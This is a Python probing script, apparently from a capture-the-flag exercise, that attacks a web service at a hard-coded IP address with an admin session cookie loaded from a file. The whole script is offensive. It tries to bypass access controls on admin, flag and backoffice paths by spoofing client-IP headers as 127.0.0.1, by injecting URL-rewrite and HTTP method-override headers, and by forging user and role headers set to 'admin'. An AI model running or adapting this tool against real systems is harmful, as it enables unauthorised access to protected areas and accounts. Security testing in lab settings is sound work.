import time,urllib.request,urllib.error,json
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
def get(path, hdrs=None, method="GET"):
    h={"Cookie":"ct_session="+ADMIN}
    if hdrs: h.update(hdrs)
    req=urllib.request.Request(B+path, headers=h, method=method)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(400)
    except urllib.error.HTTPError as e: return e.code, e.read(400)
    except Exception as e: return -1, str(e)[:80].encode()
for i in range(4): time.sleep(3)
print("== XFF/IP trust headers on common paths ==", flush=True)
ippaths=["/admin","/backoffice","/room","/decisions","/flag","/internal","/api/admin","/api/backoffice","/api/room","/api/flag"]
heads=[("X-Forwarded-For","127.0.0.1"),("X-Real-IP","127.0.0.1"),("Forwarded","for=127.0.0.1"),("Client-IP","127.0.0.1"),("True-Client-IP","127.0.0.1"),("X-Forwarded-For","127.0.0.1, 10.0.0.1")]
for hn,hv in heads:
    for p in ippaths:
        st,body=get(p, {hn:hv})
        if st!=404 and b"404 Not Found" not in body and st!=-1:
            print("IPHDR HIT",hn,hv,p,st,len(body),body[:200],flush=True)
        time.sleep(0.45)
print("== URL rewrite / method override headers ==", flush=True)
rw=[("X-Original-URL","/room"),("X-Original-URL","/backoffice"),("X-Original-URL","/decisions"),("X-Original-URL","/admin"),("X-Original-URL","/flag"),("X-Rewrite-URL","/room"),("X-Rewrite-URL","/decisions"),("X-Rewrite-URL","/backoffice"),("X-Forwarded-Prefix","/backoffice"),("X-Forwarded-Uri","/room")]
for hn,hv in rw:
    for base in ["/","/dashboard"]:
        st,body=get(base, {hn:hv})
        if st!=200 or len(body) not in (709,2122,300):
            print("RW HIT",hn,hv,base,st,len(body),body[:200],flush=True)
        time.sleep(0.45)
print("== method override GET->POST on invite/probe ==", flush=True)
for p in ["/api/invite/accept","/api/probe"]:
    for hn,hv in [("X-HTTP-Method-Override","POST"),("X-Method-Override","POST"),("X-HTTP-Method","POST")]:
        st,body=get(p, {hn:hv})
        print("METH",p,hn,st,body[:100],flush=True)
        time.sleep(0.45)
print("== user/email trust headers ==", flush=True)
for hn in ["X-Forwarded-User","X-Remote-User","X-Authenticated-User","X-Auth-Request-Email","X-Auth-Request-Groups","X-Forwarded-Email","X-Forwarded-Roles","X-User","X-Role"]:
    for p in ["/admin","/backoffice","/room","/decisions","/flag"]:
        st,body=get(p, {hn:"admin"})
        if st!=404 and b"404 Not Found" not in body and st!=-1:
            print("UHDR HIT",hn,p,st,len(body),body[:200],flush=True)
        time.sleep(0.45)
print("DONE")
